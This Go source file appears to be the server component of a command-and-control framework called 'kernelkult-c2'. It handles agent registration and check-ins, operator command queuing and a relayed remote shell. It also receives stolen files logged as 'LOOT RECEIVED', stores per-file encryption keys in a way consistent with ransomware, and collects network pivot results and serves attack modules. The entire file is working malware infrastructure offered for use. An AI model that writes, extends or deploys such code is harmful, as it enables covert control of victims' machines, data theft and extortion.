package server

import (
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"sync"
	"time"

	"github.com/ash7x/kernelkult-c2/internal/agent"
	kcrypto "github.com/ash7x/kernelkult-c2/internal/crypto"
	"github.com/gorilla/mux"
)

// Server holds references to shared state.
type Server struct {
	DB            *agent.DB
	Router        *mux.Router
	ShellBuffers  *ShellManager
	WakeUps       sync.Map // agentID -> chan struct{}
	AgentToken    string
	OperatorToken string

	// Rate limiter for /checkin
	checkinLimiter *rateLimiter
	Logger         *log.Logger
}

// rateLimiter tracks per-IP request counts with a rolling 1-minute window.
type rateLimiter struct {
	mu     sync.Mutex
	counts map[string]*ipState
}

type ipState struct {
	count   int
	resetAt time.Time
}

func newRateLimiter() *rateLimiter {
	return &rateLimiter{counts: make(map[string]*ipState)}
}

// allow returns true if the IP is under the rate limit (max req/min).
func (rl *rateLimiter) allow(ip string, max int) bool {
	rl.mu.Lock()
	defer rl.mu.Unlock()
	now := time.Now()
	st, ok := rl.counts[ip]
	if !ok || now.After(st.resetAt) {
		rl.counts[ip] = &ipState{count: 1, resetAt: now.Add(time.Minute)}
		return true
	}
	if st.count >= max {
		return false
	}
	st.count++
	return true
}

// ShellManager tracks interactive shell I/O buffers per agent.
type ShellManager struct {
	Mu     sync.Mutex
	InBuf  map[string][]string // operator -> agent commands
	OutBuf map[string][]string // agent -> operator output
	Active map[string]bool
}

// NewShellManager creates a new shell buffer manager.
func NewShellManager() *ShellManager {
	return &ShellManager{
		InBuf:  make(map[string][]string),
		OutBuf: make(map[string][]string),
		Active: make(map[string]bool),
	}
}

// GenerateToken creates a cryptographically random 32-byte token (hex-encoded).
func GenerateToken() string {
	b := make([]byte, 32)
	if _, err := rand.Read(b); err != nil {
		panic("crypto/rand failed: " + err.Error())
	}
	return hex.EncodeToString(b)
}

// NewServer creates and returns a configured server.
func NewServer(db *agent.DB, agentToken, operatorToken string, logger *log.Logger) *Server {
	s := &Server{
		DB:             db,
		Router:         mux.NewRouter(),
		ShellBuffers:   NewShellManager(),
		WakeUps:        sync.Map{},
		AgentToken:     agentToken,
		OperatorToken:  operatorToken,
		checkinLimiter: newRateLimiter(),
		Logger:         logger,
	}
	s.registerRoutes()
	return s
}

// --- Auth Middleware ---

// agentAuth validates the KK-Agent-Token header.
func (s *Server) agentAuth(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("KK-Agent-Token") != s.AgentToken {
			s.Logger.Printf("[!] UNAUTHORIZED AGENT: %s (Invalid Token)", r.RemoteAddr)
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		next.ServeHTTP(w, r)
	})
}

// operatorAuth validates the KK-Operator-Token header.
func (s *Server) operatorAuth(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("KK-Operator-Token") != s.OperatorToken {
			s.Logger.Printf("[!] UNAUTHORIZED OPERATOR: %s (Invalid Token)", r.RemoteAddr)
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		next.ServeHTTP(w, r)
	})
}

// wrapAgent is a helper to apply agentAuth to a HandlerFunc.
func (s *Server) wrapAgent(fn http.HandlerFunc) http.Handler {
	return s.agentAuth(fn)
}

// wrapOperator is a helper to apply operatorAuth to a HandlerFunc.
func (s *Server) wrapOperator(fn http.HandlerFunc) http.Handler {
	return s.operatorAuth(fn)
}

func (s *Server) registerRoutes() {
	// --- Agent-authenticated routes ---
	s.Router.Handle("/register", s.wrapAgent(s.handleRegister)).Methods("POST")
	s.Router.Handle("/checkin", s.wrapAgent(s.handleCheckin)).Methods("POST")
	s.Router.Handle("/exfil", s.wrapAgent(s.handleExfil)).Methods("POST")
	s.Router.Handle("/shell/cmd", s.wrapAgent(s.handleShellGetCmd)).Methods("GET")
	s.Router.Handle("/shell/output", s.wrapAgent(s.handleShellPutOutput)).Methods("POST")
	s.Router.Handle("/encrypt/result", s.wrapAgent(s.handleEncryptResult)).Methods("POST")
	s.Router.Handle("/pivot/result", s.wrapAgent(s.handlePivotResult)).Methods("POST")

	// Fix #2: /upload/{name} replaces the open /offerings/ FileServer
	// Only authenticated agents can download staged files.
	s.Router.Handle("/upload/{name}", s.wrapAgent(s.handleUploadDownload)).Methods("GET")

	// --- Operator-authenticated routes (admin panel) ---
	s.Router.Handle("/command", s.wrapOperator(s.handleCommand)).Methods("POST")
	s.Router.Handle("/admin/shell/start", s.wrapOperator(s.handleAdminShellStart)).Methods("POST")
	s.Router.Handle("/admin/shell/push", s.wrapOperator(s.handleAdminShellPush)).Methods("POST")
	s.Router.Handle("/admin/shell/pull", s.wrapOperator(s.handleAdminShellPull)).Methods("GET")
	s.Router.Handle("/admin/module/{name}", s.wrapAgent(s.handleModuleDownload)).Methods("GET")
}

// --- Request/Response Structures ---

type RegisterRequest struct {
	ID        string `json:"id"`
	OS        string `json:"os"`
	Hostname  string `json:"hostname"`
	Integrity string `json:"integrity"`
}

type RegisterResponse struct {
	Status    string `json:"status"`
	AgentID   string `json:"agent_id"`
	PublicKey string `json:"public_key"`
}

type CheckinRequest struct {
	ID string `json:"id"`
}

type CommandQueueRequest struct {
	AgentID string `json:"agent_id"`
	Type    string `json:"type"`
	Args    string `json:"args"`
}

type CommandResponse struct {
	Type string `json:"type"`
	Args string `json:"args"`
}

// --- Handlers ---

func (s *Server) handleRegister(w http.ResponseWriter, r *http.Request) {
	s.Logger.Printf("[>] API: REGISTER from %s", r.RemoteAddr)
	var req RegisterRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid request body", http.StatusBadRequest)
		return
	}

	privPEM, pubPEM, err := kcrypto.GenerateRSAKeyPair()
	if err != nil {
		s.Logger.Printf("[!] RSA key generation failed for %s: %v", req.ID, err)
		http.Error(w, "key generation error", http.StatusInternalServerError)
		return
	}

	if err := s.DB.RegisterAgent(req.ID, req.OS, req.Hostname, req.Integrity, string(pubPEM), string(privPEM)); err != nil {
		s.Logger.Printf("[!] Agent registration failed for %s: %v", req.ID, err)
		http.Error(w, "registration error", http.StatusInternalServerError)
		return
	}

	s.Logger.Printf("[+] Agent registered: %s (%s / %s)", req.ID, req.OS, req.Hostname)

	resp := RegisterResponse{
		Status:    "registered",
		AgentID:   req.ID,
		PublicKey: string(pubPEM),
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(resp)
}

func (s *Server) handleCheckin(w http.ResponseWriter, r *http.Request) {
	// Fix #11: Rate limit per source IP (max 20 req/min)
	ip, _, _ := net.SplitHostPort(r.RemoteAddr)
	if !s.checkinLimiter.allow(ip, 20) {
		http.Error(w, "rate limit exceeded", http.StatusTooManyRequests)
		return
	}

	var req CheckinRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid request body", http.StatusBadRequest)
		return
	}
	s.Logger.Printf("[>] API: CHECKIN from %s (Agent: %s)", r.RemoteAddr, req.ID)

	// Fix #11: Validate agent ID exists before creating long-poll goroutine
	if _, err := s.DB.GetAgent(req.ID); err != nil {
		http.Error(w, "unknown agent", http.StatusNotFound)
		return
	}

	s.DB.UpdateLastSeen(req.ID)
	s.Logger.Printf("[DB] Updated heartbeat for agent %s (CHECKIN)", req.ID)

	// Long Polling: Wait for commands if none are pending
	cmds, _ := s.DB.FetchPendingCommands(req.ID)
	if len(cmds) == 0 {
		// Create a wake-up channel for this agent
		ch := make(chan struct{}, 1)
		s.WakeUps.Store(req.ID, ch)

		// Wait for command signal or timeout
		select {
		case <-ch:
		case <-time.After(30 * time.Second):
		}

		// Clean up channel
		s.WakeUps.Delete(req.ID)

		// Re-fetch commands after wait
		cmds, _ = s.DB.FetchPendingCommands(req.ID)
	}

	var resp []CommandResponse
	for _, c := range cmds {
		resp = append(resp, CommandResponse{Type: c.Type, Args: c.Args})
	}

	if resp == nil {
		resp = []CommandResponse{}
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(resp)
}

func (s *Server) wakeUpAgent(agentID string) {
	if ch, ok := s.WakeUps.Load(agentID); ok {
		select {
		case ch.(chan struct{}) <- struct{}{}:
		default:
		}
	}
}

func (s *Server) handleCommand(w http.ResponseWriter, r *http.Request) {
	var req CommandQueueRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid request body", http.StatusBadRequest)
		return
	}

	id, err := s.DB.QueueCommand(req.AgentID, req.Type, req.Args)
	if err != nil {
		http.Error(w, "failed to queue command", http.StatusInternalServerError)
		return
	}

	// Trigger wake-up for long polling
	s.wakeUpAgent(req.AgentID)

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{"status": "queued", "command_id": id})
}

func (s *Server) handleExfil(w http.ResponseWriter, r *http.Request) {
	if err := r.ParseMultipartForm(50 << 20); err != nil {
		http.Error(w, "failed to parse form", http.StatusBadRequest)
		return
	}

	agentID := r.FormValue("agent")
	receivedHash := r.FormValue("hash")
	file, header, err := r.FormFile("file")
	if err != nil {
		http.Error(w, "missing file", http.StatusBadRequest)
		return
	}
	defer file.Close()

	data, err := io.ReadAll(file)
	if err != nil {
		http.Error(w, "read error", http.StatusInternalServerError)
		return
	}

	// Fix #9: Use SHA-256 instead of MD5 for integrity verification
	hash := sha256.Sum256(data)
	actualHash := hex.EncodeToString(hash[:])
	status := "INTEGRITY_OK"
	if actualHash != receivedHash {
		status = "CORRUPTED"
	}

	// Sanitize filename to prevent path traversal
	safeFilename := filepath.Base(header.Filename)
	savePath := filepath.Join("offerings", fmt.Sprintf("%s_%s", agentID, safeFilename))
	if err := os.WriteFile(savePath, data, 0600); err != nil {
		s.Logger.Printf("[!] Failed to save exfil from %s: %v", agentID, err)
	}

	s.Logger.Printf("[!] LOOT RECEIVED: %s from %s [Status: %s]", header.Filename, agentID, status)
	w.WriteHeader(http.StatusOK)
	fmt.Fprint(w, "OK")
}

// handleUploadDownload serves staged files to authenticated agents.
// Fix #2: Replaces the open /offerings/ FileServer.
func (s *Server) handleUploadDownload(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	// filepath.Base prevents path traversal (e.g. ../../etc/passwd)
	name := filepath.Base(vars["name"])
	if name == "" || name == "." {
		http.Error(w, "invalid file name", http.StatusBadRequest)
		return
	}

	// Fix #52: Update heartbeat during large file downloads
	// Agent ID is passed via KK-Agent-Token header (handled by auth middleware)
	if agentID, ok := r.Context().Value("agent_id").(string); ok {
		s.DB.UpdateLastSeen(agentID)
		s.Logger.Printf("[DB] Updated heartbeat for agent %s (UPLOAD/DOWNLOAD)", agentID)
	}

	filePath := filepath.Join("offerings", name)
	if _, err := os.Stat(filePath); os.IsNotExist(err) {
		http.Error(w, "not found", http.StatusNotFound)
		return
	}

	data, err := os.ReadFile(filePath)
	if err != nil {
		http.Error(w, "read error", http.StatusInternalServerError)
		return
	}

	// Fix #51: Encode as base64 and set Content-Length to the ENCODED size
	// Previously used raw data length, causing truncation on large files.
	encoded := base64.StdEncoding.EncodeToString(data)

	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", fmt.Sprintf("attachment; filename=\"%s\"", name))
	w.Header().Set("Content-Length", fmt.Sprintf("%d", len(encoded)))

	fmt.Fprint(w, encoded)
}

// --- Shell Endpoints ---

func (s *Server) handleShellGetCmd(w http.ResponseWriter, r *http.Request) {
	agentID := r.URL.Query().Get("agent")
	s.Logger.Printf("[>] API: SHELL_GET_CMD (Agent: %s)", agentID)

	// Fix #52: Update heartbeat during shell session
	s.DB.UpdateLastSeen(agentID)
	s.Logger.Printf("[DB] Updated heartbeat for agent %s (SHELL_GET)", agentID)

	// Task #27: Long-polling for shell commands
	s.ShellBuffers.Mu.Lock()
	if buf, ok := s.ShellBuffers.InBuf[agentID]; ok && len(buf) > 0 {
		cmd := buf[0]
		s.ShellBuffers.InBuf[agentID] = buf[1:]
		s.ShellBuffers.Mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]string{"cmd": cmd})
		return
	}
	s.ShellBuffers.Mu.Unlock()

	// Wait for command or timeout
	ch := make(chan struct{}, 1)
	s.WakeUps.Store("shell_"+agentID, ch)
	defer s.WakeUps.Delete("shell_" + agentID)

	select {
	case <-ch:
		s.ShellBuffers.Mu.Lock()
		if buf, ok := s.ShellBuffers.InBuf[agentID]; ok && len(buf) > 0 {
			cmd := buf[0]
			s.ShellBuffers.InBuf[agentID] = buf[1:]
			s.ShellBuffers.Mu.Unlock()
			w.Header().Set("Content-Type", "application/json")
			json.NewEncoder(w).Encode(map[string]string{"cmd": cmd})
			return
		}
		s.ShellBuffers.Mu.Unlock()
	case <-time.After(25 * time.Second):
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]string{"cmd": ""})
}

func (s *Server) handleShellPutOutput(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Agent string `json:"agent"`
		Data  string `json:"data"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		http.Error(w, "invalid body", http.StatusBadRequest)
		return
	}

	// Fix #52: Update heartbeat when receiving shell output
	s.DB.UpdateLastSeen(body.Agent)
	s.Logger.Printf("[DB] Updated heartbeat for agent %s (SHELL_PUT)", body.Agent)

	s.ShellBuffers.Mu.Lock()
	s.ShellBuffers.OutBuf[body.Agent] = append(s.ShellBuffers.OutBuf[body.Agent], body.Data)
	s.ShellBuffers.Mu.Unlock()

	w.WriteHeader(http.StatusOK)
	fmt.Fprint(w, "OK")
}

func (s *Server) handleAdminShellStart(w http.ResponseWriter, r *http.Request) {
	var req struct {
		AgentID string `json:"agent_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid request body", http.StatusBadRequest)
		return
	}

	s.ShellBuffers.Mu.Lock()
	s.ShellBuffers.Active[req.AgentID] = true
	s.ShellBuffers.InBuf[req.AgentID] = []string{}
	s.ShellBuffers.OutBuf[req.AgentID] = []string{}
	s.ShellBuffers.Mu.Unlock()

	// Trigger wake-up for long polling
	s.wakeUpAgent(req.AgentID)

	w.WriteHeader(http.StatusOK)
	fmt.Fprint(w, "OK")
}

func (s *Server) handleAdminShellPush(w http.ResponseWriter, r *http.Request) {
	var req struct {
		AgentID string `json:"agent_id"`
		Cmd     string `json:"cmd"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid request body", http.StatusBadRequest)
		return
	}
	s.Logger.Printf("[>] ADMIN: SHELL_PUSH %s (Agent: %s)", req.Cmd, req.AgentID)

	s.ShellBuffers.Mu.Lock()
	if req.Cmd == "exit" {
		s.ShellBuffers.InBuf[req.AgentID] = append(s.ShellBuffers.InBuf[req.AgentID], "exit")
		s.ShellBuffers.Active[req.AgentID] = false
	} else if req.Cmd != "" {
		s.ShellBuffers.InBuf[req.AgentID] = append(s.ShellBuffers.InBuf[req.AgentID], req.Cmd)
	}
	s.ShellBuffers.Mu.Unlock()

	s.wakeUpAgent(req.AgentID)
	// Wake up shell long-poll too
	if ch, ok := s.WakeUps.Load("shell_" + req.AgentID); ok {
		select {
		case ch.(chan struct{}) <- struct{}{}:
		default:
		}
	}

	w.WriteHeader(http.StatusOK)
	fmt.Fprint(w, "OK")
}

func (s *Server) handleAdminShellPull(w http.ResponseWriter, r *http.Request) {
	agentID := r.URL.Query().Get("agent")

	s.ShellBuffers.Mu.Lock()
	defer s.ShellBuffers.Mu.Unlock()

	var output []string
	if buf, ok := s.ShellBuffers.OutBuf[agentID]; ok && len(buf) > 0 {
		output = make([]string, len(buf))
		copy(output, buf)
		s.ShellBuffers.OutBuf[agentID] = nil
	} else {
		output = []string{}
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{"output": output})
}

func (s *Server) handleEncryptResult(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Agent  string `json:"agent"`
		Path   string `json:"path"`
		EncKey string `json:"enc_key"` // Base64 encoded encrypted AES key
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		http.Error(w, "invalid body", http.StatusBadRequest)
		return
	}

	if err := s.DB.SaveEncryptedKey(body.Agent, body.Path, body.EncKey); err != nil {
		s.Logger.Printf("[!] Failed to save encrypted key for %s: %v", body.Agent, err)
		http.Error(w, "db error", http.StatusInternalServerError)
		return
	}

	s.Logger.Printf("[+] KEY STORED: Agent %s, File: %s", body.Agent, body.Path)
	w.WriteHeader(http.StatusOK)
}

func (s *Server) handlePivotResult(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Agent   string   `json:"agent"`
		Subnet  string   `json:"subnet"`
		Results []string `json:"results"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		http.Error(w, "invalid body", http.StatusBadRequest)
		return
	}

	s.Logger.Printf("[*] PIVOT DISCOVERY (Agent %s, Subnet %s):", body.Agent, body.Subnet)
	for _, res := range body.Results {
		s.Logger.Printf("    [+] %s", res)
	}

	// Also send back to shell buffer for live visibility
	s.ShellBuffers.Mu.Lock()
	header := fmt.Sprintf("\n[PIVOT DISCOVERY: %s]\n", body.Subnet)
	s.ShellBuffers.OutBuf[body.Agent] = append(s.ShellBuffers.OutBuf[body.Agent], header)
	for _, res := range body.Results {
		s.ShellBuffers.OutBuf[body.Agent] = append(s.ShellBuffers.OutBuf[body.Agent], fmt.Sprintf("    %s\n", res))
	}
	s.ShellBuffers.Mu.Unlock()

	w.WriteHeader(http.StatusOK)
}

func (s *Server) handleModuleDownload(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	name := vars["name"]
	if name == "" {
		http.Error(w, "missing module name", http.StatusBadRequest)
		return
	}

	// Sanitize name to prevent path traversal
	name = filepath.Base(name)

	// Try both possible paths depending on where the server was started from
	candidates := []string{
		filepath.Join("modules", name),
		filepath.Join("c2", "modules", name),
	}

	for _, modulePath := range candidates {
		if _, err := os.Stat(modulePath); err == nil {
			s.Logger.Printf("[*] MODULE DOWNLOAD: %s requested (serving from %s)", name, modulePath)
			w.Header().Set("Content-Type", "application/octet-stream")
			http.ServeFile(w, r, modulePath)
			return
		}
	}

	s.Logger.Printf("[!] MODULE DOWNLOAD: %s requested but NOT FOUND (tried: %v)", name, candidates)
	http.Error(w, "module not found", http.StatusNotFound)
}
